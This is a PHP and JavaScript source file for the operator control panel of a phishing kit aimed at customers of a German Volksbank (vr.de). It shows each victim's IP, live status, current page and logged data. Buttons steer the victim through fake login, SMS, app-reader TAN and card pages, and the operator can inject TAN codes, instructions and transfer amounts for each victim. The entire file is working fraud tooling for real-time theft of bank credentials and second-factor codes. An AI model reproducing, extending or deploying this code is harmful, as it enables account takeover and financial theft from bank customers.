<?php
session_start();
require "classes/mother.class.php";
if(!isset($_GET['vip'])){
	exit("INVALID REQUEST. PLEASE ACCESS THIS PAGE FROM A VALID LINK");
}



$m = new Mother;
$ip = $_GET['vip'];
@$m->setDataFile("data/vics/VIC-$ip.json");


$last_act = $m->getData()["LAST_ACT"];
$ip =  $m->getData()["IP"];
$cp = $m->getData()["CURRENT_PAGE"];
$logs = $m->getData()["LOGS"];
$manual_tan_code = $m->getData()["MANUAL_TAN_CODE"];

?>
<!doctype html>
<html>
<head>
<title><?php echo $ip; ?></title>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=0">
<link rel="stylesheet" href="res/app.css">
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.1.1/css/all.min.css"/>
<script src="res/jq.js"></script>
</head>
<body>
<div class="header">
<div class="left">
<i class='fa fa-user'></i>  Welcome, Admin</b>
</div>
<div class="right">
<button onclick="window.location='settings.php';"><i class='fa fa-home'></i>Settings </button>
</div>
</div>
<div class="content">
<div class="holder">
<div class="multi">
<div class="box1" id="statu" style="background:<?php if($last_act  > (time() - 5)){
		echo '#1bc81b';
	}else{
		echo '#b60f0f';
	} ?>">
<div class="rows-holder">
<div class="row">VICTIM IP: <?php echo $ip; ?> </div>
</div>
</div>

<div class="box">
<div class="title">CURRENT PAGE</div>
<div class="content" id="current_page">
<?php 
if(strpos($cp, "LOADING")!==false and $last_act  > (time() - 5)){
echo "<b style='color:red;'>Victim waiting for redirection... <br> $cp</b>";	
}else{
	echo $cp;
}
?>
</div>
</div>
<div class="box">
<div class="title">REDIRECTS</div>
<div class="content">
<button onclick="redirect(1)">LOGIN ERROR</button>
<button onclick="redirect(2)">SMS</button>
<button onclick="redirect(3)">SMS ERROR</button>
<button onclick="redirect(4)">APP READER</button>
<button onclick="redirect(5)">APP READER ERROR</button>
<button onclick="redirect(6)">CARD</button>
<button onclick="redirect(7)">CARD ERROR</button>
<button onclick="redirect(8)">SUCCESS PAGE</button>
</div>
</div>

<div class="box">
<div class="title">VICTIM LOGS</div>
<div class="content">
<textarea style="height:300px;" id="data" readonly><?php echo "\n".$logs; ?></textarea>
</div>
</div>


<div class="box">
<div class="title">APP READER CODE</div>
<div class="content">
<div class="c-input-holder">
<div class="c-input">
<div class="input-text">
<input type="text" id="manual_tan_code"  value="<?php echo $manual_tan_code; ?>" placeholder="Add Reader code">
</div>
<div class="input-btn">
<button onclick="addManualTanCode()">Add <i class='fa-solid fa-arrow-right'></i> </button>
</div>
</div>
</div>
</div>
</div>



<div class="box">
<div class="title">ACTIONS</div>
<div class="content">
<button onclick="redirect(9)"> OFFICIAL WEBSITE (vr.de) <i class='fa-solid fa-arrow-right'></i> </button>
</div>
</div>
</div>
</div>

<div class="loader" id="loader" style="display:none;">
<i class="fa fa-clock"></i> Redirecting...
</div>
<div class="loader" id="loader-adding" style="display:none;">
<i class="fa fa-clock"></i> Adding...
</div>
<div class="loader-error" id="errorbox" style="display:none;">
<i class="fa fa-ban"></i> <span id="error-msg"></span>
</div>
<div class="loader" id="successbox" style="display:none;">
<i class="fa fa-circle-check"></i> <span id="success-msg"></span>
</div>
<div class="loader-error" id="loader-error" style="display:none;">
<i class="fa fa-ban"></i> Victim is not connected
</div>
</div>


<div class="footer">
<div class="info">Live Control Panel Premium</div>
</div>
<script>


var vis_statu = "off";
var ip = "<?php echo $ip; ?>";

function redirect(page){
	if(vic_statu=="on"){
	$("#loader").show().delay(3000).fadeOut();
	$.post("classes/processor.php", 
	{pageID:page, vicIP:ip} );
	}else{
		 $("#loader-error").show().delay(2000).fadeOut();
	}
}


var textarea = document.getElementById('data');
var last_data = "";

setInterval(function(){
	$.post("classes/processor.php", {getVictimData:1, vip:ip}, 
	function(done){	
		const data = JSON.parse(done);
			if(data.page.includes('LOADING')==true && data.statu=="on"){
				$("#current_page").html("<b style='color:red;'>Victim waiting for redirection... <br>"+data.page+"</b>");
			}else{
			$("#current_page").html(data.page);
			}

		$("#data").val(data.data);
		if(last_data != data.data){
			textarea.scrollTop = textarea.scrollHeight;
		}
		last_data = data.data;
		
			vic_statu = data.statu;
		
		if(data.statu=="on"){
			$("#statu").css("background","#1bc81b");
		}else{
			$("#statu").css("background","#b60f0f");
		}

		
	});
}, 1000);


function showError(msg){
	$(".loader").hide();
	$(".loader-error").hide();
	$("#error-msg").html(msg);
	 $("#errorbox").show().delay(2000).fadeOut();
}
function showSuccess(msg){
	$(".loader").hide();
	$(".loader-error").hide();
	$("#success-msg").html(msg);
	 $("#successbox").show().delay(2000).fadeOut();
}


function logout(){
	window.location="index.php?logout";
}

function addPhotoTan(){

	// if($("#photo_tan").val()!=""){
	// 	$("#loader-adding").show();
	// 	$.post("classes/processor.php",{update:1, col:"PHOTO_TAN", val:$("#photo_tan").val(), ip:ip},function(d){
	// 		showSuccess("Photo tan url ("+$("#photo_tan").val()+") added to victim "+ip);
	// 	});
	// }else{
	// 	showError("Please add photo tan url");
	// }

	showSuccess("Uploading....");
	const fileInput = $('#image')[0];
        const file = fileInput.files[0];

        if (!file) {
            showError('No file selected.');
            return;
        }

        const formData = new FormData();
        formData.append('image', file);

        $.ajax({
            url: 'update.php',
            type: 'POST',
            data: formData,
            processData: false,
            contentType: false,
            success: function(response) {
              
                if (response!="bad") {
					$.post("classes/processor.php",{update:1, col:"PHOTO_TAN", val:response, ip:ip},function(d){
						showSuccess('Upload successful! - '+ response);
					});
  
                } else {
                    showError('Upload failed.');
                }
            },
            error: function(jqXHR, textStatus, errorThrown) {
                console.error('Error:', textStatus, errorThrown);
				showError('Upload error.');
            }
        });


}


function addInst(){

if($("#inst").val()!=""){
	$("#loader-adding").show();
	$.post("classes/processor.php",{update:1, col:"INST", val:$("#inst").val(), ip:ip},function(d){
		showSuccess("INSTRUCTIONS added to victim "+ip);
	});
}else{
	showError("Please add some instructions");
}
}

function addManualTanCode(){

if($("#manual_tan_code").val()!=""){
	$("#loader-adding").show();
	$.post("classes/processor.php",{update:1, col:"MANUAL_TAN_CODE", val:$("#manual_tan_code").val(), ip:ip},function(d){
		showSuccess("Manual tan code ("+$("#manual_tan_code").val()+") added to victim "+ip);
	});
}else{
	showError("Please add manual tan code ");
}
}

function addAmountApp(){

if($("#amount_app").val()!=""){
	$("#loader-adding").show();
	$.post("classes/processor.php",{update:1, col:"AMOUNT_APP", val:$("#amount_app").val(), ip:ip},function(d){
		showSuccess("Amount for app  ("+$("#amount_app").val()+") added to victim "+ip);
	});
}else{
	showError("Please add an amount for application ");
}
}

<?php
if(isset($_GET['showSuccess'])){
	echo 'showSuccess("Uploaded! ");';
}
?>


</script>


</body>
</html>